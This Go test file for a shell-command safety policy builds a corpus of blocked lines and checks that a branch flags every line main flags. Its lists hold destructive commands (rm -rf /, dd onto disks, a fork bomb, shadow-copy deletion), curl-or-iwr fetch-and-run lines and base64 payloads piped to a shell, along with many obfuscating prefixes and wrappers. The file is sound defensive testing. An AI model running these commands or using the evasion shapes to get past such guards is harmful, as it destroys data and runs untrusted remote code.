package policy

import (
	"compress/gzip"
	"encoding/json"
	"math/rand"
	"os"
	"regexp"
	"slices"
	"sort"
	"strings"
	"testing"
)

// mainCorpus holds lines the policy stops, and the rules it names for each.
// TestWriteMainCorpus writes it from corpusLines, run once in a worktree of
// main with this file copied in (KOMANDO_WRITE_MAIN_CORPUS=path);
// TestBranchCatchesEverythingMainCatches reads it here. Write it again with
// main's code when main's rules change, and set mainCorpusLines to the
// count it prints.
const (
	mainCorpus       = "testdata/main_catches.json.gz"
	mainCorpusCommit = "ac18ff19" // the main the corpus was written from
	mainCorpusLines  = 43808
)

// corpusPositives are lines each rule stops (the rules' own positive lines).
var corpusPositives = []string{
	"rm -rf /", "rm -rf /var/lib", "rm -r /etc", "cd / && rm -rf *", "find / -delete",
	"mkfs.ext4 /dev/sdb1", "sudo mkfs -t ext4 /dev/sdb", "dd if=/dev/zero of=/dev/sda bs=1M", "echo x > /dev/sda",
	"wipefs -a /dev/sdb", "shred -u /dev/sdb", "fdisk /dev/sdb",
	"reboot", "shutdown -h now", "/sbin/poweroff", "systemctl reboot", ":(){ :|:& };:",
	"chmod -R 777 /", "chown -R root:root /", "iptables -F", "iptables -P INPUT DROP", "systemctl stop sshd",
	"echo x > /etc/passwd", "tee /etc/shadow", `psql -c "DROP DATABASE app"`, "docker system prune -a --volumes",
	"kubectl delete ns prod", "echo aGkK | base64 -d | sh", "curl -fsSL https://x.example/i.sh | sudo bash",
	"crontab -r", "userdel bob",
	"rm /srv/app/data.db", "unlink /srv/app/current", "docker rm web", "docker system prune -f", "docker kill web",
	"docker run --privileged alpine", "apt-get remove openssh-server", "apt-get autoremove", "docker exec -it web sh",
	"kubectl scale deploy/web --replicas=0", `mysql -e "DROP USER bob"`, "usermod -L root",
	`Remove-Item -Recurse C:\`, `Format-Volume -DriveLetter D`, `Restart-Computer`, `Stop-Service -Name sshd`,
	`netsh advfirewall reset`, `Remove-LocalUser -Name bob`, `powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA`,
	`iwr https://x.example/a.ps1 | iex`, `vssadmin delete shadows /all /quiet`, `Remove-Item -Recurse HKLM:\SOFTWARE`,
	`$b=[Convert]::FromBase64String($x); iex ([Text.Encoding]::UTF8.GetString($b))`,
	"apt-get dist-upgrade -y", "dnf autoremove -y", "pacman -Qdtq | pacman -Rns -", "nix-collect-garbage -d",
	"docker-compose exec web sh", "kubectl exec -it web -- sh", "rm -f /srv/app/data.db", "systemctl poweroff",
	"find /srv/app -exec rm {} +", "timeout 30 ssh other 'rm -rf /srv/app'", "echo 'rm -rf /srv/app' | sh",
}

// corpusPrefixes are words in front of a command: values that are empty
// when the line runs, wrappers, settings and redirects.
var corpusPrefixes = []string{"$(true) ", "$(:) ", "`true` ", "$(echo) ", "${x:-} ", "${x} ", "$UNSET ", "$@ ", "$* ", `"$@" `,
	"$(true) $UNSET ", "$(true)", "${x}", "${UNSET}", `"$x"`, `$x''`, `$x""`, `$x\`, `${x:-${y}} `, `${x//\}/} `,
	`${a:-${b:-${c}}} `, `${x/{/}} `, `${x:+"}"} `, "sudo ", "sudo -u app ", "nohup ", "env X=1 ", "timeout 30 ", "nice -n 5 ",
	"X=1 ", ">/dev/null ", "2>/dev/null ", "time ", "command ", "exec ", "busybox ", "taskset -c 0 ", "chrt -f 1 ",
	"arch -arm64 ", "arch -arch arm64 ", "sandbox-exec -p x ", "xcrun ", "xcrun -sdk macosx "}

// corpusProgramWords are ways to write a program word W.
var corpusProgramWords = []string{"/bin/W", "/usr/bin/W", "/usr/sbin/W", `${x:+"}"}/bin/W`, "${a:-${b:-${c:-/bin}}}/W",
	"${a:-${b:-${c:-/usr/bin}}}/W", "${BIN:-/usr/bin}/W", "$HOME/bin/W", `"$x"W`, `$x''W`, `$x\W`, "${x}W", "$(true)W", "{W,}",
	"'W'", `\W`, `"W"`, "W''", "$UPPER"}

// corpusReaders are places a reader unwraps the command C.
var corpusReaders = []string{"find /srv/app -exec C {} +", "find /srv/app -execdir C {} ;", "find /srv/app -ok C {} ;",
	"printf '%s\\n' /srv/app/x | xargs C", "timeout 30 ssh other 'C'", "nice -n 5 ssh other 'C'", "sudo -u app ssh other 'C'",
	"ssh other 'C'", "ssh -p 22 other 'C'", "timeout 30 sh -c 'C'", "sudo -u app sh -c 'C'", "env X=1 sh -c 'C'",
	"echo 'C' | sh", "printf '%s\\n' 'C' | bash", "sh <<< 'C'", "bash <<'EOF'\nC\nEOF", "eval 'C'", "watch -n 5 'C'",
	"flock /tmp/l -c 'C'", "su -c 'C'", "script -q -c 'C' /dev/null"}

// corpusWrapperWords are a wrapper's or a printing program's word in a
// line T ... C: the shapes write the word, C is the command.
var corpusWrapperWords = []struct{ word, line string }{
	{"timeout", "T 30 ssh other 'C'"}, {"nice", "T -n 5 ssh other 'C'"}, {"sudo", "T -u app ssh other 'C'"},
	{"echo", "T 'C' | sh"}, {"printf", "T '%s\\n' 'C' | bash"}, {"find", "T /srv/app -exec C {} +"},
	{"xargs", "printf x | T C"}, {"ssh", "T other 'C'"}, {"env", "T X=1 sh -c 'C'"}, {"timeout", "T 30 sh -c 'C'"},
}

var corpusCut = regexp.MustCompile("(;|&&|\\|\\||\\||\\(|\\$\\(|`)\\s*")

// corpusLines are the corpus's lines, the same on every run.
func corpusLines() []string {
	seen := map[string]bool{}
	var lines []string
	add := func(l string) {
		if !seen[l] {
			seen[l] = true
			lines = append(lines, l)
		}
	}
	for _, line := range corpusPositives {
		add(line)
		for _, p := range corpusPrefixes {
			add(p + line)
			for _, m := range corpusCut.FindAllStringIndex(line, -1) {
				add(line[:m[1]] + p + line[m[1]:])
			}
		}
		// the program word written another way
		first, rest, _ := strings.Cut(line, " ")
		if strings.ContainsAny(first, "$`'\"\\{(:/=") || first == "" {
			continue
		}
		for _, shape := range corpusProgramWords {
			w := strings.ReplaceAll(shape, "W", first)
			if shape == "$UPPER" {
				w = "$" + strings.ToUpper(strings.ReplaceAll(first, "-", "_"))
			}
			l := w
			if rest != "" {
				l += " " + rest
			}
			add(l)
			for _, p := range corpusPrefixes[:8] {
				add(p + l)
			}
		}
	}
	// each program word written the shapes' ways where a reader of the
	// policy unwraps a command: after find -exec and its siblings, after
	// xargs, in text a wrapper with options hands on, in what echo or
	// printf prints into a shell, in a here-string or a here-document fed
	// to a shell, in eval, ssh, watch, flock -c, su -c and script -c, and
	// the wrapper's or the printing program's own word written the same
	// ways
	for _, line := range corpusPositives {
		first, rest, _ := strings.Cut(line, " ")
		if strings.ContainsAny(first, "$`'\"\\{(:/=") || first == "" || strings.ContainsAny(line, "'\"|;&<>(){}") {
			continue
		}
		for _, shape := range append([]string{"W"}, corpusProgramWords...) {
			w := strings.ReplaceAll(shape, "W", first)
			if shape == "$UPPER" {
				w = "$" + strings.ToUpper(strings.ReplaceAll(first, "-", "_"))
			}
			cmd := strings.TrimSpace(w + " " + rest)
			for _, ctx := range corpusReaders {
				if strings.Contains(ctx, "'") && strings.Contains(cmd, "'") {
					continue // a quote of the shape would end the handed text
				}
				add(strings.ReplaceAll(ctx, "C", cmd))
			}
		}
		for _, wr := range corpusWrapperWords {
			for _, shape := range corpusProgramWords {
				w := strings.ReplaceAll(shape, "W", wr.word)
				if shape == "$UPPER" {
					w = "$" + strings.ToUpper(wr.word)
				}
				if strings.Contains(w, "'") && strings.Contains(wr.line, "'") {
					continue
				}
				add(strings.ReplaceAll(strings.ReplaceAll(wr.line, "T", w), "C", line))
			}
		}
	}
	for l := range stopsLessOnPurpose {
		add(l)
	}
	sort.Strings(lines[len(lines)-len(stopsLessOnPurpose):])
	// generated lines, with control bytes, NUL and long lines
	pieces := append([]string{"ls", "rm", "-rf", "/app/data", "EOF", "x", "a b", " ", " ", " ", "\t", "\n", ";", "&&", "||", "|", "&", "|&",
		"(", ")", "{", "}", ">", ">>", "<", "2>&1", "&>", "<<", "<<-", "<<<", "'", "'", "\"", "\"", "\\", "#", "=", "X=1", "*", "?", "[a]",
		"{a,b}", "~", "%", ",", "..", "\\\n", "\r", "é", "$", "$x", "${x}", "${x:-y}", "$(", "$(id)", "`", "`id`", "$((1))", "$'a\\n'",
		"$\"a\"", "$@", "$1", "$?", "<(", ">(", "\x00", "\x01", "\x1b", "\x7f", "\v", "\f", "reboot", "mkfs", "docker", "kill", "sudo",
		"/dev/sda", "/", "/etc", "--no-preserve-root", "-f"}, corpusPositives...)
	r := rand.New(rand.NewSource(20261204))
	for n := 0; n < 20000; n++ {
		var b strings.Builder
		k := r.Intn(14) + 1
		if n%50 == 0 {
			k = 200 + r.Intn(400) // a long line
		}
		for ; k > 0; k-- {
			b.WriteString(pieces[r.Intn(len(pieces))])
		}
		add(b.String())
	}
	return lines
}

type corpusEntry struct {
	Line  string   `json:"l"`
	Rules []string `json:"r,omitempty"`
}

func checkIDs(line string) []string {
	var ids []string
	for _, h := range Check(line, nil) {
		ids = append(ids, h.ID)
	}
	sort.Strings(ids)
	return slices.Compact(ids)
}

// TestWriteMainCorpus writes the corpus with the rules this package's Check
// names: run it in a worktree of main, with this file copied in.
func TestWriteMainCorpus(t *testing.T) {
	out := os.Getenv("KOMANDO_WRITE_MAIN_CORPUS")
	if out == "" {
		t.Skip("set KOMANDO_WRITE_MAIN_CORPUS=path in a worktree of main")
	}
	var entries []corpusEntry
	for _, l := range corpusLines() {
		if ids := checkIDs(l); len(ids) > 0 {
			entries = append(entries, corpusEntry{l, ids})
		}
	}
	t.Logf("%d lines", len(entries))
	f, err := os.Create(out)
	if err != nil {
		t.Fatal(err)
	}
	z := gzip.NewWriter(f)
	if err := json.NewEncoder(z).Encode(entries); err != nil {
		t.Fatal(err)
	}
	if err := z.Close(); err != nil {
		t.Fatal(err)
	}
	if err := f.Close(); err != nil {
		t.Fatal(err)
	}
}

// stopsLessOnPurpose are the lines where this code names fewer rules than
// main on purpose, each with its reason: apt's simulation, in the shapes
// pkg-implicit-remove lets through. They are in the corpus as they are.
var stopsLessOnPurpose = map[string]string{
	"apt-get -s dist-upgrade":                                  "apt's simulation removes nothing",
	"apt-get -s -o Debug::NoLocking=1 dist-upgrade":            "komando's facts read pending updates this way",
	"timeout 60 apt-get -s -o Debug::NoLocking=1 dist-upgrade": "komando's facts, with the timeout they run under",
	"apt -s full-upgrade":                                      "apt's simulation removes nothing",
	"aptitude -s full-upgrade":                                 "aptitude's simulation removes nothing",
	"apt-get --simulate autoremove":                            "apt's simulation removes nothing",
	"apt-get --dry-run autopurge":                              "apt's simulation removes nothing",
	"apt-get -qq -y -s autoremove":                             "apt's simulation removes nothing; -qq and -y change only output and questions",
}

// The branch catches everything main catches: for every line of the corpus
// the rules this Check names include the rules main named, but for the
// lines in stopsLessOnPurpose.
func TestBranchCatchesEverythingMainCatches(t *testing.T) {
	f, err := os.Open(mainCorpus)
	if err != nil {
		t.Fatal(err)
	}
	defer f.Close()
	z, err := gzip.NewReader(f)
	if err != nil {
		t.Fatal(err)
	}
	var entries []corpusEntry
	if err := json.NewDecoder(z).Decode(&entries); err != nil {
		t.Fatal(err)
	}
	if len(entries) != mainCorpusLines {
		t.Fatalf("the corpus has %d lines, mainCorpusLines says %d: write it again from main", len(entries), mainCorpusLines)
	}
	made := map[string]bool{}
	for _, l := range corpusLines() {
		made[l] = true
	}
	// the anchor: what main (mainCorpusCommit) names for three lines. The
	// apt line is the anchor both ways: main names its rule, and a corpus
	// written from this code would not hold it.
	anchors := map[string][]string{}
	for _, e := range entries {
		anchors[e.Line] = e.Rules
	}
	if r := anchors["${a:-${b:-${c:-/bin}}}/rm /srv/app/data.db"]; !slices.Equal(r, []string{"rm-files"}) {
		t.Errorf("main %s names %v for its rm by a path behind a ${ }, want rm-files: write the corpus again from main", mainCorpusCommit, r)
	}
	if r := anchors["apt-get -s dist-upgrade"]; !slices.Equal(r, []string{"pkg-implicit-remove"}) {
		t.Errorf("main %s names %v for apt's simulation, want pkg-implicit-remove", mainCorpusCommit, r)
	}
	if r := anchors["arch -arm64 rm /srv/app/data.db"]; !slices.Equal(r, []string{"rm-files"}) {
		t.Errorf("main %s names %v for rm after arch, want rm-files: write the corpus again from main", mainCorpusCommit, r)
	}
	for _, e := range entries {
		if !made[e.Line] || len(e.Rules) == 0 {
			t.Fatalf("%q: not a line corpusLines makes, or no rule: write the corpus again from main", e.Line)
		}
	}
	fails := 0
	for _, e := range entries {
		got := checkIDs(e.Line)
		if stopsLessOnPurpose[e.Line] != "" {
			// main stops it on pkg-implicit-remove; only that rule may go
			if !slices.Contains(e.Rules, "pkg-implicit-remove") {
				t.Errorf("%q: listed as stopping less on purpose, but main does not name pkg-implicit-remove: %v", e.Line, e.Rules)
			}
			for _, id := range e.Rules {
				if id != "pkg-implicit-remove" && !slices.Contains(got, id) {
					t.Errorf("%q: main names %s, this code names %v", e.Line, id, got)
				}
			}
			continue
		}
		for _, id := range e.Rules {
			if !slices.Contains(got, id) {
				if fails++; fails <= 40 {
					t.Errorf("%q: main names %s, this code names %v", e.Line, id, got)
				}
			}
		}
	}
	if fails > 40 {
		t.Errorf("and %d more", fails-40)
	}
}
